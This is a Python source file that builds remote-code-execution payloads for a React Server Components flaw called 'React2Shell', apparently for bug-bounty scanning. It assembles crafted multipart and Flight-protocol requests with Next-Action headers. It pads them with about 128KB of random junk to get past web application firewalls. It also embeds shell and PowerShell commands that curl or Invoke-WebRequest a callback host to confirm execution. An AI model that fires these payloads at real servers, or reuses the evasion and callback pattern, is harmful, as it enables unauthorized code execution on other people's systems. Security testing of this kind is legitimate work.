"""
RCE payload generation and testing for React2Shell vulnerability
"""

import os
import secrets
import string
import random
import threading
from typing import Optional, Dict, Any
from urllib.parse import urlparse


class PayloadTester:
    """
    Active RCE payload testing with OS fingerprinting and multiple payload variants.
    
    Integrates techniques from:
    - Assetnote react2shell-scanner (41*271=11111 math payload)
    - lachlan2k POC variants (Webpack gadget chains)
    - WAF bypass with junk data prepending
    - Callback verification for definitive RCE proof
    """
    
    # Deterministic math for RCE verification
    MATH_A = 41
    MATH_B = 271
    EXPECTED_RESULT = 11111  # 41 * 271
    
    # WAF bypass junk data size (bytes)
    DEFAULT_WAF_JUNK_SIZE = 128 * 1024  # 128KB
    
    def __init__(
        self,
        callback_url: Optional[str] = None,
        waf_junk_size: Optional[int] = None,
        timeout: int = 15,
        researcher: Optional[str] = None
    ):
        """
        Initialize payload tester.
        
        Args:
            callback_url: Webhook URL for RCE verification (or CALLBACK_URL env var)
            waf_junk_size: Size of junk data for WAF bypass (default: 128KB)
            timeout: Request timeout in seconds
            researcher: Bug bounty handle for X-Bug-Bounty-Handle header
        """
        # Check environment variable first, then argument
        self.callback_url = callback_url or os.environ.get('CALLBACK_URL')
        self.waf_junk_size = waf_junk_size or self.DEFAULT_WAF_JUNK_SIZE
        self.timeout = timeout
        self.researcher = researcher
        self._lock = threading.Lock()
        
        # Stats
        self.rce_confirmed_count = 0
        self.os_fingerprints: Dict[str, Dict[str, Any]] = {}  # host -> OS info
        self.successful_payloads: Dict[str, Dict[str, Any]] = {}  # host -> payload info
    
    def generate_junk_data(self, size: Optional[int] = None) -> str:
        """
        Generate random junk data for WAF bypass
        
        Args:
            size: Size in bytes (default: self.waf_junk_size)
            
        Returns:
            Random string of specified size
        """
        size = size or self.waf_junk_size
        chars = string.ascii_letters + string.digits
        return ''.join(random.choice(chars) for _ in range(size))
    
    def build_rce_payload_unix(self, callback_url: Optional[str] = None) -> Dict[str, Any]:
        """
        Build Unix shell RCE payload using the Assetnote math calculation technique.
        Payload executes: echo $((41*271)) which outputs 11111
        """
        callback = callback_url or self.callback_url
        
        # Build the shell command
        if callback:
            cmd = f'sh -c "result=$((41*271)); curl -s {callback}?r=$result"'
        else:
            cmd = 'sh -c "echo $((41*271))"'
        
        return self._build_multipart_payload(cmd)
    
    def build_rce_payload_windows(self, callback_url: Optional[str] = None) -> Dict[str, Any]:
        """
        Build Windows PowerShell RCE payload.
        Payload executes: [int](41*271) which outputs 11111
        """
        callback = callback_url or self.callback_url
        
        # Build the PowerShell command
        if callback:
            cmd = f'powershell -c "$r=41*271; Invoke-WebRequest -Uri \'{callback}?r=$r\' -UseBasicParsing"'
        else:
            cmd = 'powershell -c "41*271"'
        
        return self._build_multipart_payload(cmd)
    
    def _build_multipart_payload(self, command: str) -> Dict[str, Any]:
        """
        Build multipart form data payload for RCE.
        Based on Assetnote scanner technique.
        """
        import io
        
        boundary = '----WebKitFormBoundary' + secrets.token_hex(8)
        
        # Build multipart body
        body_parts = []
        
        # Action ID field
        body_parts.append(f'--{boundary}\r\n')
        body_parts.append('Content-Disposition: form-data; name="0"\r\n')
        body_parts.append('\r\n')
        body_parts.append('x\r\n')
        
        # Command field
        body_parts.append(f'--{boundary}\r\n')
        body_parts.append('Content-Disposition: form-data; name="1"\r\n')
        body_parts.append('\r\n')
        body_parts.append(f'{command}\r\n')
        
        body_parts.append(f'--{boundary}--\r\n')
        
        body = ''.join(body_parts)
        
        headers = {
            'Content-Type': f'multipart/form-data; boundary={boundary}',
            'Next-Action': 'x',
            'Accept': '*/*',
        }
        
        if self.researcher:
            headers['X-Bug-Bounty-Handle'] = self.researcher
        
        return {
            'headers': headers,
            'body': body,
            'boundary': boundary
        }
    
    def _build_flight_payload(self, payload_obj: Dict[str, Any]) -> Dict[str, Any]:
        """
        Build React Flight protocol payload.
        Used for lachlan2k POC variants.
        """
        import json
        
        # Serialize to Flight protocol format
        flight_data = json.dumps(payload_obj)
        
        headers = {
            'Content-Type': 'text/x-component',
            'Next-Action': 'x',
            'Accept': '*/*',
        }
        
        if self.researcher:
            headers['X-Bug-Bounty-Handle'] = self.researcher
        
        return {
            'headers': headers,
            'body': flight_data
        }

